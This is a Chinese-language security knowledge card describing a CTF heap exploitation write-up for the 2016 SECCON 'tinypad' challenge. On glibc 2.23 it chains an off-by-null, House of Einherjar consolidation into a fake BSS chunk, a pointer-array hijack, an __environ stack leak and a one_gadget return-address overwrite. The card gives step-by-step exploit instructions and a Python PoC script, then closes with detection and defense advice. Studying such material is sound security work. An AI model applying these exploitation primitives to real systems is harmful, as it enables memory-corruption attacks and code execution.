---
id: binary-pwn-heap-tinypad-einherjar-bss-fake-chunk-environ-onegadget
title: 2016_seccon_tinypad：off-by-null House of Einherjar 合并到 BSS 伪造 chunk，再用全局指针数组读 __environ 并把返回地址改成 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: tinypad-einherjar-bss-fake-chunk-pointer-array-environ-onegadget
aliases:
- tinypad
- House of Einherjar tinypad
- BSS 伪造 chunk 合并
- tinypad 指针数组
- environ 泄露栈
- off-by-null 合并到 top
tags:
- pwn
- heap
- glibc223
- house-of-einherjar
- off-by-null
- fake-chunk
- bss
- environ
- one-gadget
- chunk-overlap
- ctf
cve: []
affected_versions: glibc 2.23（原文 exp 使用 libc-2.23.so，无 tcache）
severity: high
confidence: medium
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V706
  verified_at: '2026-11-13T22:17:20+08:00'
  notes: 已对照原文与18张截图核对：UAF泄露(heap=0x603000/libc=0x7ffff7a0d000/offset=0x10b0)、tinypad头部fake chunk(0x100/0x10b0/4个0x602040指针)、payload(0xe8+environ/0xe8+0x602148)、environ-0xf0=__libc_start_main+240、Q退出one_gadget whoami=F4atherw1t均与截图一致；affected_versions标注为原文exp环境libc-2.23.so（无tcache），非原文声明的影响区间，未改动；修正fake chunk unlink校验描述为原文的FD/BK/FDsize/BKsize自指（去掉2.23不存在的chunksize==prev_size检查表述）；作者关于原文2.27阻断与既有HoF卡2.29节点不一致的记录属实（已核既有卡注明2.29）；未重跑PoC，heap低3字节掩码与environ偏移依赖环境
---

## 一句话结论

当菜单堆题在 `read` 后固定补一个 `\0`（off-by-null）、`delete` 只清 size 不清指针（UAF 可读）且用 BSS 全局数组保存 chunk 指针时，可以把 `tinypad` 全局缓冲区本身伪造成一个 chunk：用 off-by-null 清掉相邻 chunk 的 `PREV_INUSE` 并把 `prev_size` 指向 BSS 中的 fake chunk，`free` 时向后合并到 BSS 并把 top 拉到全局区附近；随后两次 `malloc` 覆盖全局 `size/ptr` 数组，让第 1 个指针指向 `__environ` 泄露栈地址、第 2 个指针指向第 1 个指针槽，即可把第 1 个指针改成 `__libc_start_main+240` 返回地址并用 one_gadget 覆盖，退出时 getshell。

## 原理

- **off-by-null 的来源**：题目的 `read_until(buf, size, '\n')` 在读完 size 字节后无条件执行 `buf[i] = 0`，当输入刚好填满 `size` 时，这个 0 落在下一个 chunk 的 `size` 字段最低字节上。若下一个 chunk 的 size 低字节为 `0x01`（`PREV_INUSE`），写 0 后变成 `0x00`，即清掉「前一个 chunk 在使用中」标志。
- **UAF 泄露**：`delete` 把全局数组里的 size 置 0 但没有把指针置空，且菜单会继续打印该指针内容，因此释放后的 chunk 的 `fd/bk` 可被读出：小/unsorted bin 的 fd 指向 `main_arena` 附近可算 libc 基址，堆内指针可算 heap 基址（原文用 `& 0xffffff` 取低 3 字节再减固定偏移，依赖该题堆地址低字节布局）。
- **在 BSS 伪造 chunk**：全局 `tinypad` 缓冲区（本例 0x602040）是 `edit` 的暂存区，`edit` 先 `strcpy(tinypad, chunk_ptr)`、再把用户输入写进 tinypad、最后 `strcpy(chunk_ptr, tinypad)`。因此只要把 fake chunk 头写进 tinypad 起始处——`prev_size`、`size=offset`、`fd=bk=tinypad`——BSS 里就有了一颗自指双链表、可通过 unlink 检查的 fake chunk。
- **向后合并到 BSS**：把被合并 chunk 的 `prev_size` 改成「chunk2 地址 − tinypad 地址」并清掉它的 `PREV_INUSE`，`free(chunk2)` 时 `_int_free` 按 `prev_size` 回退到 tinypad 并 unlink fake chunk：`fd/bk` 需自指，且因 `size=offset` 大到落入 large chunk 范围，还要额外满足 fd_nextsize/bk_nextsize 的自指校验（原文归纳为检查 FD、BK、FDsize、BKsize，故 payload 写 4 个 tinypad 指针），合并块起点落到 BSS；相邻的已释放 chunk3+4 也会被向前合并，最终合并块一路接到 top。此后 `malloc` 从 BSS 附近开始切块，返回的数据区正好覆盖全局 `size/ptr` 数组。
- **指针数组变成任意读写**：把第 1 个槽的 `size` 设为可读长度、`ptr` 设为 `__environ`，菜单打印第 1 项时就会把 `__environ` 的值（栈上 envp 指针）当成字符串输出，泄露栈地址；把第 2 个槽的 `ptr` 设为第 1 个槽的地址（0x602148），`edit(2)` 就能改写第 1 个槽的 `ptr`，把它改成 `__environ-0xf0`（按目标 gdb 标定的 `__libc_start_main+240` 返回地址），再 `edit(1)` 即向该返回地址写入 one_gadget，`Q` 退出时 `main` 返回触发。
- **为什么必须没有 tcache**：glibc 2.23 无 tcache，`free` 的 0xf0/0x110 大小 chunk 直接走 unsorted/small bin 的合并逻辑；若开启 tcache，需先把对应 tcache 填满才能走到合并路径（见关联卡）。

## 触发条件

- 菜单堆题同时具备：add 的读取函数在末尾补 `\0`（off-by-null）、delete 不置空指针且能回显释放内容（UAF 泄露）、malloc 大小上限 ≤ 0x100（让受害 chunk 的 size 低字节为 0x01）。
- 全局 chunk `size/ptr` 数组位于 NO PIE 的 BSS 固定地址，或已泄露二进制基址；存在一个固定在 BSS、内容可控的暂存缓冲区（本例 `edit` 的 tinypad）。
- glibc 2.23（无 tcache）或对应大小的 tcache 已被填满；能拿到 libc 与 heap 地址。
- 目标二进制启动方式固定，`environ` 到 `__libc_start_main+240` 返回地址的栈偏移可用 gdb 标定。

## 利用步骤

1. 申请 4 个 chunk（如 0xe0/0xf0/0x100/0x100），依次 `delete(3)`、`delete(1)`；利用 UAF 打印读出 chunk1 的堆指针（算 heap）与 chunk3 的 `main_arena` 指针（算 libc）。
2. 计算 `chunk2_addr = heap + 0xf0`、`offset = chunk2_addr - tinypad_addr`（本例 0x10b0）。
3. `add(0xe8, 'g'*(0xe8-8) + p64(offset))`：复用 chunk1 的空间，末尾 8 字节写入 chunk2 的 `prev_size`，off-by-null 把 chunk2 的 size 低字节清 0（清 `PREV_INUSE`）。
4. `delete(4)` 让 chunk3+chunk4 合并，使 chunk2 与合并块相邻；`edit(2, p64(0x100)+p64(offset)+p64(tinypad_addr)*4)` 把 fake chunk 头写进 tinypad：size=offset、fd=bk=tinypad。
5. `delete(2)` 触发向后合并：chunk2 合并到 BSS fake chunk，并与后面的 chunk3+4、top 连成一个大空闲块，起始于 tinypad。
6. 两次 `add`（如 0xe0、0x100）从该空闲块切出数据区覆盖全局数组：第 1 槽 size=0xe8、ptr=`libc_base+environ`；第 2 槽 size=0xe8、ptr=第 1 槽地址（0x602148）。
7. 菜单打印第 1 项，读出 `__environ` 的 8 字节栈地址；用 gdb 标定的偏移算出 `__libc_start_main+240` 返回地址（本例 `environ-0xf0`）。
8. `edit(2, p64(返回地址))` 改第 1 槽 ptr 指向返回地址；`edit(1, p64(one_gadget))` 把 one_gadget 写到返回地址；发送 `Q` 让 main 正常返回触发 one_gadget。

## PoC

关键步骤（偏移按原文环境；完整 exp 见原文，需按目标 libc 重算 gadget 与 environ 偏移）：

```python
# 1) 布局与 UAF 泄露
add(0xe0, b"A"*0xe0); add(0xf0, b"B"*0xf0)
add(0x100, b"C"*0x100); add(0x100, b"D"*0x100)
delete(3); delete(1)
heap = (u64(recv(8)) & 0xffffff) - 0x1f0
libc_base = u64(recvuntil(b"\x7f")[-6:].ljust(8, b"\x00")) - 0x3c4b78

# 2) 伪造 prev_size + off-by-null 清 chunk2 的 PREV_INUSE
tinypad = 0x602040
offset = (heap + 0xf0) - tinypad
add(0xe8, b"g"*(0xe8-8) + p64(offset))
delete(4)                                  # 3+4 合并

# 3) tinypad 处写 fake chunk（size=offset、fd=bk=自身）
edit(2, p64(0x100) + p64(offset) + p64(tinypad)*4)
delete(2)                                  # 向后合并到 BSS，top 被拉到全局区

# 4) 切块覆盖全局 size/ptr 数组，读 environ、改返回地址
payload  = p64(0xe8) + p64(libc_base + libc.sym["environ"])
payload += p64(0xe8) + p64(0x602148)
add(0xe0, b"t"*0xe0)
add(0x100, payload)
stack_env = u64(recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
edit(2, p64(stack_env - 0xf0))             # 第 1 槽 ptr -> __libc_start_main+240
edit(1, p64(libc_base + one_gadget))
p.sendline(b"Q")
```

## 变体与关联

- **与 tcache 版 Einherjar 的区别**：[[binary-pwn-heap-house-of-einherjar-offby-null-fake-chunk-tcache-poison]] 的 fake chunk 在堆内、合并后靠 tcache poisoning 任意分配（glibc 2.32/2.35）；本卡 fake chunk 在 BSS 暂存区、合并块直接接到 top，靠覆盖全局指针数组获得读写，是同一原语在不同 glibc/题型的落地。
- **与 environ 打栈卡的区别**：[[binary-pwn-heap-environ-leak-fixed-offset-stack-hijack]] 用 tcache 毒化把 chunk 落到 `environ-0x400` 再越界读；本卡用 Einherjar 合并 + 指针数组直接把 `__environ` 当字符串打印，写返回地址走同一「environ→栈」桥梁。
- **其它收尾**：合并到 BSS 后也可覆盖 GOT、`__malloc_hook`/`__free_hook`（glibc 2.23）、`_IO_list_all` 等；本例选 `__libc_start_main+240` + one_gadget，是因为程序退出时 main 正常返回。
- **注意**：原文 `heap_addr = (leak & 0xffffff) - 0x1f0` 依赖该题堆地址低 3 字节布局，换环境需改用完整泄露/偏移计算；`environ-0xf0` 也需按目标启动环境用 gdb 重新标定。

## 检测与防御

- 代码侧：读取函数严格按 `size` 截断，禁止在边界外补 `\0`（off-by-null 根因）；delete 后立即把指针与 size 置空，消除 UAF 泄露；chunk 指针数组加下标上界与状态位校验。
- 分配器侧：升级 glibc 启用 tcache/safe-linking 并开启 `glibc.malloc.check`/ASan；对 unlink 的 `fd/bk` 自指、`prev_size` 与实际 chunk 距离不一致等做一致性校验（高版本 glibc 已有 `corrupted size vs. prev_size` 等检测）。
- 检测：程序出现 `free(): invalid next size (normal)`、`corrupted size vs. prev_size while consolidating`、`corrupted double-linked list` 等报错；堆外 BSS 地址被 `malloc` 返回、`environ` 值被当作字符串输出、返回地址落在非代码段。
- 缓解：启用 PIE 隐藏 BSS 地址、对菜单索引与指针数组做双重校验；高版本 glibc + safe-linking 只能抬高门槛，不能替代 off-by-null 与 UAF 的根因修复。
